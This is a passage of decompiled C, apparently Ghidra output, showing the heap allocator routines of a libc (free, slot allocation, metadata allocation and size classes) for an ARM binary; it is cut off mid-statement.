    pcVar1 = (code *)software_udf(0,0x1c228);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0xc) >> uVar6 & 1) != 0) {
    pcVar1 = (code *)software_udf(0,0x1c23c);
    (*pcVar1)();
  }
  if ((*(uint *)(uVar2 + 0x10) >> uVar6 & 1) != 0) {
    pcVar1 = (code *)software_udf(0,0x1c250);
    (*pcVar1)();
  }
  if (((int *)(uVar2 & DAT_0001c320))[1] != *(int *)(DAT_0001c31c + 0x1c268) ||
      *(int *)(uVar2 & DAT_0001c320) != *(int *)(DAT_0001c31c + 0x1c264)) {
    pcVar1 = (code *)software_udf(0,0x1c27c);
    (*pcVar1)();
  }
  uVar4 = *(ushort *)(uVar2 + 0x14) >> 6 & 0x3f;
  if (uVar4 < 0x30) {
    iVar3 = uVar6 * *(ushort *)(DAT_0001c324 + 0x1c2a4 + uVar4 * 2);
    if (iVar3 - uVar5 != 0 && (int)uVar5 <= iVar3) {
      pcVar1 = (code *)software_udf(0,0x1c2b0);
      (*pcVar1)();
    }
    uVar4 = (uint)*(ushort *)(DAT_0001c328 + 0x1c2c8 + (*(ushort *)(uVar2 + 0x14) >> 5 & 0x7e));
    if ((int)uVar5 < (int)(uVar6 * uVar4 + uVar4)) {
LAB_0001c2f0:
      if ((*(uint *)(uVar2 + 0x14) & DAT_0001c320) == 0) {
        return;
      }
      if (uVar5 <= ((*(uint *)(uVar2 + 0x14) & 0xfffff00f) >> 4) - 1) {
        return;
      }
      pcVar1 = (code *)software_udf(0,0x1c314);
      (*pcVar1)();
    }
  }
  else if ((*(ushort *)(uVar2 + 0x14) & 0xfc0) == 0xfc0) goto LAB_0001c2f0;
  pcVar1 = (code *)software_udf(0,0x1c2dc);
  (*pcVar1)();
}

// ---- get_stride @ 0001c32c ----

int get_stride(int param_1)

{
  uint uVar1;
  
  if (((*(byte *)(param_1 + 0x14) & 0x1f) == 0) &&
     (uVar1 = *(uint *)(param_1 + 0x14) & 0xfffff000, uVar1 != 0)) {
    return uVar1 - 0x10;
  }
  return (uint)*(ushort *)(DAT_0001c374 + 0x1c36c + (*(ushort *)(param_1 + 0x14) >> 5 & 0x7e)) << 4;
}

// ---- nontrivial_free @ 0001c378 ----

undefined4 * nontrivial_free(undefined4 *param_1,int *param_2,uint param_3)

{
  code *pcVar1;
  byte bVar2;
  int iVar3;
  undefined4 uVar4;
  uint uVar5;
  int iVar6;
  char cVar7;
  int iVar8;
  undefined1 *puVar9;
  uint uVar10;
  uint uVar11;
  undefined4 *puVar12;
  int *piVar13;
  int *piVar14;
  undefined8 uVar15;
  undefined4 *local_28;
  int *local_24;
  
  uVar11 = param_2[4] | param_2[3];
  uVar10 = *(byte *)(param_2 + 5) & 0x1f;
  uVar5 = *(ushort *)(param_2 + 5) >> 6 & 0x3f;
  local_28 = param_1;
  local_24 = param_2;
  if ((uVar11 + (1 << (param_3 & 0xff)) != ~(-2 << uVar10)) ||
     ((*(byte *)(param_2 + 5) & 0x20) == 0)) {
    if (uVar11 != 0) goto LAB_0001c688;
    if (0x2f < uVar5) {
      pcVar1 = (code *)software_udf(0,0x1c660);
      (*pcVar1)();
    }
LAB_0001c664:
    if (*(int **)(DAT_0001c6e4 + 0x1c674 + (uVar5 + 0xc) * 4) != param_2) {
      queue(DAT_0001c6e4 + 0x1c674 + (uVar5 + 0xc) * 4,param_2);
    }
LAB_0001c688:
    do {
      uVar10 = param_2[4];
      uVar5 = a_cas(param_2 + 4,uVar10,1 << (param_3 & 0xff) | uVar10);
    } while (uVar10 != uVar5);
    *param_1 = 0;
    param_1[1] = 0;
    return param_1;
  }
  piVar13 = (int *)param_2[1];
  if (uVar5 < 0x30) {
    uVar15 = get_stride(param_2);
    uVar5 = (uint)((ulonglong)uVar15 >> 0x20);
    if ((((uint)uVar15 < (uint)*(ushort *)(DAT_0001c6c4 + 0x1c3ec + uVar5 * 2) << 4) ||
        ((param_2[5] & 0xfffff000U) == 0)) || (param_2 != piVar13)) goto LAB_0001c600;
    if (((uVar5 - 7 < 0x20) && (99 < *(byte *)(DAT_0001c6c8 + 0x1c428 + uVar5 + 0x1c9))) &&
       (uVar10 = uVar10 + 1,
       0x13 < uVar10 || *(uint *)(DAT_0001c6c8 + 0x1c428 + (uVar5 + 0x3c) * 4) < uVar10 * 9)) {
      if (uVar11 != 0) goto LAB_0001c688;
      goto LAB_0001c664;
    }
  }
  else {
LAB_0001c600:
    if (piVar13 == (int *)0x0) goto LAB_0001c514;
    if (0x2f < (int)uVar5) {
      pcVar1 = (code *)software_udf(0,0x1c610);
      (*pcVar1)();
    }
  }
  piVar13 = (int *)param_2[1];
  iVar8 = DAT_0001c6cc + 0x1c470;
  iVar6 = uVar5 + 0xc;
  piVar14 = *(int **)(iVar8 + iVar6 * 4);
  if (param_2 == piVar13) {
    piVar13 = (int *)0x0;
LAB_0001c494:
    *(int **)(iVar8 + iVar6 * 4) = piVar13;
  }
  else {
    iVar3 = *param_2;
    *(int **)(iVar3 + 4) = piVar13;
    *piVar13 = iVar3;
    if (param_2 == *(int **)(iVar8 + iVar6 * 4)) goto LAB_0001c494;
  }
  param_2[1] = 0;
  *param_2 = 0;
  if ((piVar14 == param_2) && (iVar6 = *(int *)(DAT_0001c6d0 + 0x1c4b8 + iVar6 * 4), iVar6 != 0)) {
    if (*(int *)(iVar6 + 0xc) != 0) {
      pcVar1 = (code *)software_udf(0,0x1c4cc);
      (*pcVar1)();
    }
    iVar8 = 2 << (*(byte *)(*(int *)(iVar6 + 8) + 4) & 0x1f);
    do {
      uVar10 = *(uint *)(iVar6 + 0x10);
      uVar5 = a_cas(iVar6 + 0x10,uVar10,-iVar8 & uVar10);
    } while (uVar10 != uVar5);
    *(uint *)(iVar6 + 0xc) = iVar8 - 1U & uVar10;
  }
LAB_0001c514:
  uVar5 = *(ushort *)(param_2 + 5) >> 6 & 0x3f;
  if (uVar5 < 0x30) {
    *(uint *)(DAT_0001c6d4 + 0x1c538 + (uVar5 + 0x3c) * 4) =
         (*(int *)(DAT_0001c6d4 + 0x1c538 + (uVar5 + 0x3c) * 4) - (*(byte *)(param_2 + 5) & 0x1f)) +
         -1;
  }
  puVar12 = (undefined4 *)param_2[2];
  if ((param_2[5] & 0xfffff000U) == 0) {
    uVar4 = get_meta(puVar12);
    bVar2 = *(byte *)((int)puVar12 + -3);
    *(undefined4 *)param_2[2] = 0;
    nontrivial_free(&local_28,uVar4,bVar2 & 0x1f);
    piVar13 = local_24;
    puVar12 = local_28;
  }
  else {
    if (*(char *)(DAT_0001c6d8 + 0x1c760) == -1) {
      iVar6 = 0;
      puVar9 = (undefined1 *)(DAT_0001c6d8 + 0x1c720);
      do {
        iVar6 = iVar6 + 1;
        *puVar9 = 0;
        puVar9 = puVar9 + 1;
      } while (iVar6 != 0x20);
      cVar7 = '\x01';
    }
    else {
      cVar7 = *(char *)(DAT_0001c6d8 + 0x1c760) + '\x01';
    }
    iVar6 = DAT_0001c6dc;
    *(char *)(DAT_0001c6dc + 0x1c7a0) = cVar7;
    if (uVar5 - 7 < 0x20) {
      (&UNK_0001c759)[iVar6 + uVar5] = cVar7;
    }
    piVar13 = (int *)(param_2[5] & 0xfffff000);
  }
  memset(param_2,0,0x18);
  queue(DAT_0001c6e0 + 0x1c5f8,param_2);
  *param_1 = puVar12;
  param_1[1] = piVar13;
  return param_1;
}

// ---- __libc_free @ 0001c6e8 ----

void __libc_free(int param_1)

{
  code *pcVar1;
  byte bVar2;
  int iVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  uint uVar10;
  uint uVar11;
  void *local_30;
  size_t local_2c;
  
  if (param_1 != 0) {
    iVar3 = get_meta();
    iVar4 = get_stride();
    uVar10 = *(byte *)(param_1 + -3) & 0x1f;
    iVar9 = iVar4 * uVar10 + *(int *)(iVar3 + 8) + 0x10;
    iVar4 = iVar4 + -4;
    uVar6 = (uint)(*(byte *)(param_1 + -3) >> 5);
    uVar8 = iVar9 + iVar4;
    if (4 < uVar6) {
      if (uVar6 != 5) {
        pcVar1 = (code *)software_udf(0,0x1c738);
        (*pcVar1)();
      }
      uVar6 = *(uint *)(uVar8 - 4);
      if (uVar6 < 5) {
        pcVar1 = (code *)software_udf(0,0x1c748);
        (*pcVar1)();
      }
      if (*(char *)(uVar8 - 5) != '\0') {
        pcVar1 = (code *)software_udf(0,0x1c758);
        (*pcVar1)();
      }
    }
    if (uVar8 - param_1 < uVar6) {
      pcVar1 = (code *)software_udf(0,0x1c768);
      (*pcVar1)();
    }
    if (*(char *)(uVar8 - uVar6) != '\0') {
      pcVar1 = (code *)software_udf(0,0x1c77c);
      (*pcVar1)();
    }
    if (*(char *)(iVar9 + iVar4) != '\0') {
      pcVar1 = (code *)software_udf(0,0x1c78c);
      (*pcVar1)();
    }
    bVar2 = *(byte *)(iVar3 + 0x14);
    *(undefined1 *)(param_1 + -3) = 0xff;
    *(undefined2 *)(param_1 + -2) = 0;
    iVar7 = *(int *)(DAT_0001c8f8 + 0x1c7e0);
    uVar6 = 1 << uVar10;
    if (((uint)(iVar7 << 1) <= (uVar8 ^ iVar9 - 1U)) && ((*(byte *)(iVar3 + 0x14) & 0x1f) != 0)) {
      uVar11 = -iVar9 & iVar7 - 1U;
      uVar8 = iVar4 - uVar11 & -iVar7;
      if (uVar8 != 0) {
        piVar5 = __errno_location();
        iVar4 = *piVar5;
        madvise((void *)(iVar9 + uVar11),uVar8,8);
        *piVar5 = iVar4;
      }
    }
    iVar4 = DAT_0001c8fc;
    do {
      uVar11 = *(uint *)(iVar3 + 0x10);
      uVar8 = *(uint *)(iVar3 + 0xc) | uVar11;
      if ((uVar6 & uVar8) != 0) {
        pcVar1 = (code *)software_udf(0,0x1c844);
        (*pcVar1)();
      }
      if ((uVar11 == 0) || (uVar6 + uVar8 == ~(-2 << (bVar2 & 0x1f)))) {
        if (*(char *)(DAT_0001c900 + 0x1c89f) != '\0') {
          __lock(DAT_0001c904 + 0x1c8b0);
        }
        nontrivial_free(&local_30,iVar3,uVar10);
        __unlock(DAT_0001c908 + 0x1c8d0);
        if (local_2c == 0) {
          return;
        }
        piVar5 = __errno_location();
        iVar3 = *piVar5;
        munmap(local_30,local_2c);
        *piVar5 = iVar3;
        return;
      }
      if (*(char *)(iVar4 + 0x1c837) == '\0') {
        *(uint *)(iVar3 + 0x10) = uVar6 + uVar11;
        return;
      }
      uVar8 = a_cas(iVar3 + 0x10,uVar11);
    } while (uVar11 != uVar8);
  }
  return;
}

// ---- queue @ 0001c90c ----

void queue(int *param_1,int *param_2)

{
  code *pcVar1;
  int *piVar2;
  int iVar3;
  
  if (param_2[1] != 0) {
    pcVar1 = (code *)software_udf(0,0x1c918);
    (*pcVar1)();
  }
  if (*param_2 != 0) {
    pcVar1 = (code *)software_udf(0,0x1c928);
    (*pcVar1)();
  }
  piVar2 = (int *)*param_1;
  if (piVar2 != (int *)0x0) {
    param_2[1] = (int)piVar2;
    iVar3 = *piVar2;
    *param_2 = iVar3;
    *(int **)(iVar3 + 4) = param_2;
    *(int **)param_2[1] = param_2;
    return;
  }
  param_2[1] = (int)param_2;
  *param_2 = (int)param_2;
  *param_1 = (int)param_2;
  return;
}

// ---- get_stride @ 0001c964 ----

int get_stride(int param_1)

{
  uint uVar1;
  
  if (((*(byte *)(param_1 + 0x14) & 0x1f) == 0) &&
     (uVar1 = *(uint *)(param_1 + 0x14) & 0xfffff000, uVar1 != 0)) {
    return uVar1 - 0x10;
  }
  return (uint)*(ushort *)(DAT_0001c9ac + 0x1c9a4 + (*(ushort *)(param_1 + 0x14) >> 5 & 0x7e)) << 4;
}

// ---- enframe @ 0001c9b0 ----

void enframe(int param_1,undefined4 param_2,int param_3,uint param_4)

{
  uint uVar1;
  code *pcVar2;
  int iVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  bool bVar7;
  undefined8 uVar8;
  
  uVar8 = get_stride();
  iVar4 = (int)uVar8;
  uVar6 = (iVar4 - param_3) - 4;
  iVar3 = iVar4 * (int)((ulonglong)uVar8 >> 0x20) + *(int *)(param_1 + 8) + 0x10;
  bVar7 = *(char *)(iVar3 + -3) != '\0';
  if (bVar7) {
    param_4 = (uint)*(ushort *)(iVar3 + -2);
  }
  else {
    param_4 = param_4 & 0xff;
  }
  if (bVar7) {
    param_4 = param_4 + 1 & 0xff;
  }
  uVar1 = uVar6 >> 4;
  iVar4 = iVar3 + iVar4 + -4;
  if (*(char *)(iVar3 + -4) != '\0') {
    pcVar2 = (code *)software_udf(0,0x1ca0c);
    (*pcVar2)();
  }
  if (uVar1 < param_4) {
    uVar6 = uVar1 | uVar6 >> 5;
    uVar6 = uVar6 | uVar6 >> 2;
    param_4 = param_4 & (uVar6 | uVar6 >> 4);
    if (uVar1 < param_4) {
      param_4 = (param_4 - uVar1) - 1;
    }
    if (uVar1 < param_4) {
      pcVar2 = (code *)software_udf(0,0x1ca3c);
      (*pcVar2)();
    }
  }
  if (param_4 != 0) {
    *(short *)(iVar3 + -2) = (short)param_4;
    *(undefined1 *)(iVar3 + -3) = 0xe0;
    iVar3 = iVar3 + param_4 * 0x10;
    *(undefined1 *)(iVar3 + -4) = 0;
  }
  iVar5 = *(int *)(param_1 + 8);
  *(char *)(iVar3 + -3) = (char)((ulonglong)uVar8 >> 0x20);
  *(short *)(iVar3 + -2) = (short)((uint)(iVar3 - (iVar5 + 0x10)) >> 4);
  param_3 = (iVar4 - iVar3) - param_3;
  if ((param_3 != 0) && (*(undefined1 *)(iVar4 - param_3) = 0, 4 < param_3)) {
    *(int *)(iVar4 + -4) = param_3;
    param_3 = 5;
    *(undefined1 *)(iVar4 + -5) = 0;
  }
  *(byte *)(iVar3 + -3) = (*(byte *)(iVar3 + -3) & 0x1f) + (char)param_3 * ' ';
  return;
}

// ---- size_to_class @ 0001cab4 ----

uint size_to_class(int param_1)

{
  uint uVar1;
  uint uVar2;
  
  uVar2 = param_1 + 3U >> 4;
  if (param_1 + 3U < 0xa0) {
    return uVar2;
  }
  uVar2 = uVar2 + 1;
  uVar1 = (0x1e - LZCOUNT(uVar2)) * 4;
  if (*(ushort *)(DAT_0001cb08 + (0x1e - LZCOUNT(uVar2)) * 8 + 0x1cad6) < uVar2) {
    uVar1 = uVar1 + 2;
  }
  if (*(ushort *)(DAT_0001cb0c + 0x1cafc + uVar1 * 2) < uVar2) {
    uVar1 = uVar1 + 1;
  }
  return uVar1;
}

// ---- wrlock @ 0001cb10 ----

void wrlock(void)

{
  if (*(char *)(DAT_0001cb30 + 0x1cb1f) == '\0') {
    return;
  }
  __lock((int)&DAT_0001cb30 + DAT_0001cb34);
  return;
}

// ---- step_seq @ 0001cb38 ----

void step_seq(void)

{
  int iVar1;
  char cVar2;
  undefined1 *puVar3;
  
  if (*(char *)(DAT_0001cb84 + 0x1cd34) == -1) {
    iVar1 = 0;
    puVar3 = (undefined1 *)(DAT_0001cb84 + 0x1ccf4);
    do {
      iVar1 = iVar1 + 1;
      *puVar3 = 0;
      puVar3 = puVar3 + 1;
    } while (iVar1 != 0x20);
    cVar2 = '\x01';
  }
  else {
    cVar2 = *(char *)(DAT_0001cb84 + 0x1cd34) + '\x01';
  }
  *(char *)(DAT_0001cb88 + 0x1cd70) = cVar2;
  return;
}

// ---- __malloc_atfork @ 0001cb8c ----

void __malloc_atfork(int param_1)

{
  if (param_1 < 0) {
    wrlock();
    return;
  }
  if (param_1 != 0) {
    *(undefined4 *)(DAT_0001cbbc + 0x1cbac) = 0;
    return;
  }
  __unlock((int)&DAT_0001cbbc + DAT_0001cbc0);
  return;
}

// ---- __malloc_alloc_meta @ 0001cbc4 ----
int * __malloc_alloc_meta(void)

{
  bool bVar1;
  int iVar2;
  void *pvVar3;
  uint __len;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  int *piVar7;
  undefined4 *puVar8;
  int iVar9;
  int *piVar10;
  undefined4 *__addr;
  int local_20;
  undefined4 local_1c;
  
  iVar9 = DAT_0001cee8;
  if (*(int *)(DAT_0001cee0 + 0x1cbdc) == 0) {
    local_20 = (int)&local_20 * DAT_0001cee4;
    iVar4 = 0;
    local_1c = 0;
    while( true ) {
      iVar2 = DAT_0001ceec;
      iVar6 = *(int *)(*(int *)(iVar9 + 0x1cc08) + iVar4);
      if (iVar6 == 0) break;
      if (iVar6 == 0x19) {
        memcpy(&local_20,(void *)(*(int *)(*(int *)(iVar9 + 0x1cc08) + iVar4 + 4) + 8),8);
      }
      iVar4 = iVar4 + 8;
    }
    *(int *)(DAT_0001ceec + 0x1cc24) = local_20;
    *(undefined4 *)(iVar2 + 0x1cc28) = local_1c;
    *(undefined4 *)(iVar2 + 0x1cc2c) = 1;
  }
  iVar9 = DAT_0001cef0;
  piVar10 = *(int **)(DAT_0001cef0 + 0x1cc48);
  __len = *(uint *)(DAT_0001cef4 + 0x1cc5c);
  if (piVar10 == (int *)0x0) {
    if (*(int *)(DAT_0001cef0 + 0x1cc50) == 0) {
      if (__len < 0x1000) {
        __len = 0x1000;
      }
      if ((*(int *)(DAT_0001cef0 + 0x1cc54) == 0) &&
         (iVar9 = *(int *)(DAT_0001cef0 + 0x1ce2c), iVar9 != -1)) {
        if (iVar9 != 0) {
          iVar4 = iVar9 + __len;
        }
        else {
          software_interrupt(0);
          *(undefined4 *)(DAT_0001cef0 + 0x1ce2c) = 0;
          iVar4 = __len * 2;
        }
        software_interrupt(0);
        if (iVar9 == 0) {
          mmap64(*(void **)(DAT_0001cef8 + 0x1ced0),__len,0,0x32,-1,0);
        }
        iVar9 = DAT_0001cefc;
        *(int *)((int)&DAT_0001ceec + DAT_0001cefc) = iVar4;
        *(uint *)(iVar9 + 0x1cd24) = iVar4 - __len;
        bVar1 = false;
        *(uint *)(iVar9 + 0x1cd14) = __len >> 0xc;
      }
      else {
        bVar1 = true;
      }
      iVar9 = DAT_0001cf00;
      if (*(int *)(DAT_0001cf00 + 0x1cd30) == 0) {
        iVar4 = 2 << (*(uint *)(DAT_0001cf00 + 0x1cd34) & 0xff);
        pvVar3 = mmap64((void *)0x0,iVar4 * __len,0,0x22,-1,0);
        if (pvVar3 == (void *)0xffffffff) {
          return (int *)0x0;
        }
        *(uint *)(iVar9 + 0x1cd30) = (__len >> 0xc) * (iVar4 + -1);
        *(uint *)(iVar9 + 0x1cd40) = (int)pvVar3 + __len;
        *(int *)(iVar9 + 0x1cd34) = *(int *)(iVar9 + 0x1cd34) + 1;
      }
      __addr = *(undefined4 **)(DAT_0001cf04 + 0x1cdb4);
      if (((uint)__addr & __len - 1) != 0) {
        bVar1 = false;
      }
      if (((bVar1) && (iVar9 = mprotect(__addr,__len,3), iVar9 != 0)) &&
         (piVar10 = __errno_location(), *piVar10 != 0x26)) {
        return (int *)0x0;
      }
      iVar9 = DAT_0001cf08;
      *(int *)(DAT_0001cf08 + 0x1cdc8) = *(int *)(DAT_0001cf08 + 0x1cdc8) + -1;
      *(undefined4 **)(iVar9 + 0x1cdd8) = __addr + 0x400;
      if (*(int *)(iVar9 + 0x1cdd4) == 0) {
        *(undefined4 **)(iVar9 + 0x1cdd0) = __addr;
      }
      else {
        *(undefined4 **)(*(int *)(iVar9 + 0x1cdd4) + 8) = __addr;
      }
      iVar9 = DAT_0001cf0c;
      puVar8 = (undefined4 *)(DAT_0001cf0c + 0x1cddc);
      *(undefined4 **)(DAT_0001cf0c + 0x1ce04) = __addr;
      uVar5 = *(undefined4 *)(iVar9 + 0x1cde0);
      *__addr = *puVar8;
      __addr[1] = uVar5;
      __addr[3] = 0xaa;
      *(undefined4 *)(iVar9 + 0x1cdf4) = 0xaa;
      *(undefined4 **)(iVar9 + 0x1cdf0) = __addr + 4;
    }
    iVar9 = DAT_0001cf10;
    piVar10 = *(int **)(DAT_0001cf10 + 0x1ce14);
    *(int *)(DAT_0001cf10 + 0x1ce18) = *(int *)(DAT_0001cf10 + 0x1ce18) + -1;
    *(int **)(iVar9 + 0x1ce14) = piVar10 + 6;
  }
  else {
    piVar7 = (int *)piVar10[1];
    if (piVar10 == piVar7) {
      piVar7 = (int *)0x0;
    }
    else {
      iVar4 = *piVar10;
      *(int **)(iVar4 + 4) = piVar7;
      *piVar7 = iVar4;
      if (piVar10 != *(int **)(iVar9 + 0x1cc48)) goto LAB_0001cc70;
    }
    *(int **)(iVar9 + 0x1cc48) = piVar7;
  }
LAB_0001cc70:
  piVar10[1] = 0;
  *piVar10 = 0;
  return piVar10;
}

// ---- alloc_slot @ 0001cf18 ----

int alloc_slot(uint param_1,int param_2)

{
  bool bVar1;
  code *pcVar2;
  byte bVar3;
  ushort uVar4;
  bool bVar5;
  uint uVar6;
  void *__s;
  undefined4 *puVar7;
  char cVar8;
  int iVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  uint uVar14;
  int *piVar15;
  uint uVar16;
  size_t __len;
  int iVar17;
  undefined4 *puVar18;
  uint uVar19;
  undefined8 uVar20;
  
  iVar17 = param_1 + 0xc;
  iVar12 = DAT_0001d5c0 + 0x1cf2c;
  piVar15 = *(int **)(iVar12 + iVar17 * 4);
  if (piVar15 != (int *)0x0) {
    uVar6 = piVar15[3];
    if (uVar6 == 0) {
      piVar13 = (int *)piVar15[1];
      if (piVar15[4] != 0) {
        *(int **)(iVar12 + iVar17 * 4) = piVar13;
LAB_0001d1f8:
        uVar6 = piVar13[4];
        if ((uVar6 == ~(-2 << (*(byte *)(piVar13 + 5) & 0x1f))) &&
           ((*(byte *)(piVar13 + 5) & 0x20) != 0)) {
          piVar13 = (int *)piVar13[1];
          *(int **)(DAT_0001d5e8 + 0x1d22c + iVar17 * 4) = piVar13;
          uVar6 = piVar13[4];
        }
        iVar12 = piVar13[2];
        uVar14 = *(byte *)(iVar12 + 4) & 0x1f;
        piVar15 = piVar13;
        if ((uVar6 & ~(-2 << uVar14)) == 0) {
          piVar15 = (int *)piVar13[1];
          if (piVar13 == piVar15) {
            iVar10 = uVar14 + 2;
            iVar9 = (uint)*(ushort *)
                           (DAT_0001d5f4 + 0x1d2e0 + (*(ushort *)(piVar15 + 5) >> 5 & 0x7e)) * 0x10;
            uVar6 = iVar9 * iVar10 + 0x10;
            while (uVar14 = iVar9 + uVar6, (int)(uVar6 ^ uVar14 - 1) < 0x1000) {
              iVar10 = iVar10 + 1;
              uVar6 = uVar14;
            }
            iVar9 = (*(byte *)(piVar15 + 5) & 0x1f) + 1;
            if (iVar10 <= iVar9) {
              iVar9 = iVar10;
            }
            *(byte *)(iVar12 + 4) = (char)iVar9 - 1U & 0x1f | *(byte *)(iVar12 + 4) & 0xe0;
          }
          else {
            *(int **)(DAT_0001d5ec + 0x1d260 + iVar17 * 4) = piVar15;
          }
        }
        if (piVar15[3] != 0) {
          pcVar2 = (code *)software_udf(0,0x1d270);
          (*pcVar2)();
        }
        iVar12 = 2 << (*(byte *)(piVar15[2] + 4) & 0x1f);
        puVar18 = (undefined4 *)(DAT_0001d5f0 + 0x1d29c);
        do {
          uVar6 = piVar15[4];
          uVar14 = -iVar12 & uVar6;
          do {
            uVar20 = (*(code *)*puVar18)(uVar6,uVar14);
            uVar14 = (uint)((ulonglong)uVar20 >> 0x20);
            if ((int)uVar20 == 0) {
              uVar6 = iVar12 - 1U & uVar6;
              piVar15[3] = uVar6;
              if (uVar6 == 0) {
                pcVar2 = (code *)software_udf(0,0x1d55c);
                (*pcVar2)();
              }
              uVar14 = (*(ushort *)(piVar15 + 5) >> 6 & 0x3f) - 7;
              if (uVar14 < 0x20) {
                iVar12 = DAT_0001d610 + 0x1d584 + uVar14;
                cVar8 = *(char *)(iVar12 + 0x1d0);
                if (cVar8 != '\0') {
                  *(char *)(iVar12 + 0x1d0) = cVar8 + -1;
                }
              }
              goto LAB_0001d594;
            }
          } while (uVar6 == piVar15[4]);
        } while( true );
      }
      if (piVar15 == piVar13) {
        *(undefined4 *)(iVar12 + iVar17 * 4) = 0;
      }
      else {
        iVar9 = *piVar15;
        *(int **)(iVar9 + 4) = piVar13;
        *piVar13 = iVar9;
        if (piVar15 == *(int **)(iVar12 + iVar17 * 4)) {
          *(int **)(iVar12 + iVar17 * 4) = piVar13;
        }
      }
      piVar15[1] = 0;
      *piVar15 = 0;
      piVar13 = *(int **)(DAT_0001d5c4 + 0x1cfa0 + iVar17 * 4);
      if (piVar13 != (int *)0x0) goto LAB_0001d1f8;
    }
    else {
LAB_0001d594:
      uVar14 = -uVar6 & uVar6;
      piVar15[3] = uVar6 & ~-uVar6;
      if (uVar14 != 0) {
        return 0x1f - LZCOUNT(-uVar14 & uVar14);
      }
    }
  }
  uVar6 = (uint)*(ushort *)(DAT_0001d5c8 + 0x1cfb8 + param_1 * 2);
  __s = (void *)__malloc_alloc_meta();
  iVar12 = uVar6 * 0x10;
  if (__s != (void *)0x0) {
    iVar9 = param_1 + 0x3c;
    uVar19 = *(uint *)(DAT_0001d5cc + 0x1cfd8 + iVar9 * 4);
    uVar14 = *(uint *)(DAT_0001d5d0 + 0x1d004);
    if ((int)param_1 < 9) {
      if (uVar19 < (uint)*(byte *)(DAT_0001d5d4 + 0x1cffc + param_1 * 3) << 2) {
        if (uVar19 < (uint)*(byte *)(DAT_0001d5d4 + 0x1cffc + param_1 * 3 + 1) << 2) {
          iVar10 = 2;
        }
        else {
          iVar10 = 1;
        }
      }
      else {
        iVar10 = 0;
      }
      uVar16 = (uint)*(byte *)(DAT_0001d5d8 + 0x1d02c + param_1 * 3 + iVar10);
    }
    else {
      for (uVar16 = (uint)*(byte *)(DAT_0001d5f8 + 0x1d350 + (param_1 & 3));
          ((uVar16 & 1) == 0 && (uVar19 < uVar16 << 2)); uVar16 = (int)uVar16 >> 1) {
      }
      for (; 0xfffff < iVar12 * uVar16; uVar16 = (int)uVar16 >> 1) {
      }
    }
    if ((uVar16 == 1) && (iVar12 + 0x10U <= uVar14 >> 1)) {
      uVar16 = 2;
    }
    if (uVar14 >> 1 < iVar12 * uVar16 + 0x10) {
      if (param_1 - 7 < 0x20) {
        iVar10 = DAT_0001d5dc + 0x1d074 + (param_1 - 7);
        bVar3 = *(byte *)(iVar10 + 0x1d0);
        bVar1 = 99 < bVar3;
        if ((*(byte *)(iVar10 + 0x1b0) != 0) &&
           ((int)((uint)*(byte *)(DAT_0001d5dc + 0x1d264) - (uint)*(byte *)(iVar10 + 0x1b0)) < 10))
        {
          if (bVar3 < 99) {
            cVar8 = bVar3 + 1;
          }
          else {
            cVar8 = -0x6a;
          }
          *(char *)(iVar10 + 0x1d0) = cVar8;
        }
      }
      else {
        bVar1 = false;
      }
      uVar6 = step_seq();
      if (((uint)((int)param_1 < 0x20) & ~param_1) != 0) {
        uVar19 = uVar19 + *(int *)(DAT_0001d5e0 + 0x1d0e0 + (param_1 + 0x3d) * 4);
      }
      bVar1 = (bool)(bVar1 ^ 1);
      bVar5 = bVar1;
      if (uVar16 << 2 <= uVar19) {
        bVar5 = false;
      }
      if (bVar5) {
        uVar11 = param_1 & 3;
        if (uVar11 == 1) {
          if (uVar14 * 8 < uVar6) {
            uVar16 = 2;
          }
        }
        else if (uVar11 == 2) {
          if (uVar14 * 4 < uVar6) {
            uVar16 = 3;
          }
        }
        else if (uVar11 == 0) {
          if (uVar14 * 2 < uVar6) {
            uVar16 = 5;
          }
          if (uVar14 * 8 < uVar6) {
            uVar16 = 3;
          }
        }
      }
      if (7 < uVar16) {
        bVar1 = false;
      }
      __len = (0xfffffff0 - iVar12 * uVar16 & uVar14 - 1) + iVar12 * uVar16 + 0x10;
      if (bVar1) {
        uVar6 = (0xffffffecU - param_2 & uVar14 - 1) + param_2 + 0x14;
        if (uVar6 < iVar12 + 0x10U) {
          uVar16 = 1;
          __len = uVar6;
        }
        else if ((uVar14 << 2 <= uVar6) && (uVar19 < uVar16 << 1)) {
          uVar16 = 1;
          __len = uVar6;
        }
      }
      puVar7 = (undefined4 *)mmap64((void *)0x0,__len,3,0x22,-1,0);
      iVar10 = DAT_0001d5fc;
      if (puVar7 != (undefined4 *)0xffffffff) {
        *(uint *)((int)__s + 0x14) = *(uint *)((int)__s + 0x14) & 0xfff | __len & 0xfffff000;
        *(int *)(iVar10 + 0x1d3e0) = *(int *)(iVar10 + 0x1d3e0) + 1;
        iVar12 = __aeabi_uidiv(0xff0,iVar12);
        uVar6 = iVar12 - 1;
        if ((int)uVar16 <= (int)uVar6) {
          uVar6 = uVar16 - 1;
        }
        uVar6 = uVar6 & ~((int)uVar6 >> 0x1f);
LAB_0001d3f8:
        iVar12 = DAT_0001d600 + 0x1d40c;
        *(uint *)(iVar12 + iVar9 * 4) = *(int *)(iVar12 + iVar9 * 4) + uVar16;
        *(int *)((int)__s + 0xc) = (2 << (uVar6 & 0xff)) + -1;
        *(int *)((int)__s + 0x10) = ((2 << (uVar16 - 1 & 0xff)) - *(int *)((int)__s + 0xc)) + -1;
        bVar3 = *(byte *)(puVar7 + 1);
        *(undefined4 **)((int)__s + 8) = puVar7;
        *(byte *)(puVar7 + 1) = (byte)uVar6 & 0x1f | bVar3 & 0xe0;
        uVar4 = *(ushort *)((int)__s + 0x14);
        iVar9 = *(int *)((int)__s + 0xc);
        *puVar7 = __s;
        *(ushort *)((int)__s + 0x14) =
             (ushort)(uVar16 - 1) & 0x1f | 0x20 | (ushort)((param_1 & 0x3f) << 6) | uVar4 & 0xf000;
        *(int *)((int)__s + 0xc) = iVar9 + -1;
        queue(iVar12 + iVar17 * 4,__s);
        return 0;
      }
      memset(__s,0,0x18);
      iVar12 = DAT_0001d5e4 + 0x1d1ec;
    }
    else {
      iVar10 = iVar12 * uVar16 + 0xc;
      iVar12 = size_to_class(iVar10);
      iVar10 = alloc_slot(iVar12,iVar10);
      if (-1 < iVar10) {
        puVar7 = (undefined4 *)
